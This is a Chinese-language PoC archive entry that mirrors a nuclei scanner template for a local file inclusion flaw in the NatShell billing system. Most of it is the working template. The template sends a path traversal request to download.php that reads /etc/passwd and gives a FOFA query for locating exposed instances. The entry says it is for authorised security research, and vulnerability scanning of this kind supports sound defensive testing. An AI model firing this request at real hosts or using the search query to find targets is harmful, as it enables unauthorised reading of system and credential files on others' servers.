---
title: 'natshell-path-traversal: NatShell - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: NatShell
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/natshell-path-traversal.yaml
biupoc_url: https://poc.biu.life/ti/sibr7bpMWkSI2spGbul5YpLn1UmnPHs4vfMEzi80rLB38Xmrrpl-C8XxzrVd5e8Aseuumq-H7iN8qNdUCsOcRNctcClZvEbvTYqNbM7s
references:
- https://github.com/Elsfa7-110/kenzer-templates/blob/main/nuclei/natshell-path-traversal.yaml
- https://www.youtube.com/watch?v=xvPi77cPTKs
- https://github.com/projectdiscovery/nuclei-templates
- https://www.scribd.com/document/750003702/nykaa
- https://www.ddosi.org/one-fox-v5/
---

# natshell-path-traversal: NatShell - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sibr7bpMWkSI2spGbul5YpLn1UmnPHs4vfMEzi80rLB38Xmrrpl-C8XxzrVd5e8Aseuumq-H7iN8qNdUCsOcRNctcClZvEbvTYqNbM7s) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：NatShell
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

NatShell is vulnerable to local file inclusion.

## PoC

```yaml
id: natshell-path-traversal

info:
  name: NatShell - Local File Inclusion
  author: pikpikcu
  severity: high
  description: NatShell is vulnerable to local file inclusion.
  reference:
    - https://mp.weixin.qq.com/s/g4YNI6UBqIQcKL0TRkKWlw
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
    fofa-query: title="蓝海卓越计费管理系统"
  tags: natshell,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/download.php?file=../../../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "toor:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100e8bc4b2f3d59816c8d0b76204ba3191ff017acae12f4139a6a42ff2cf8425c1102201b809a5685525cfb037922cb386c679930024e32d6c357781990d9846422b1d4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_natshell-path-traversal-natshell-local-file-inclusion.yaml`](../../pocs/2025/2025_natshell-path-traversal-natshell-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/natshell-path-traversal.yaml
- https://github.com/Elsfa7-110/kenzer-templates/blob/main/nuclei/natshell-path-traversal.yaml
- https://www.youtube.com/watch?v=xvPi77cPTKs
- https://github.com/projectdiscovery/nuclei-templates
- https://www.scribd.com/document/750003702/nykaa
- https://www.ddosi.org/one-fox-v5/
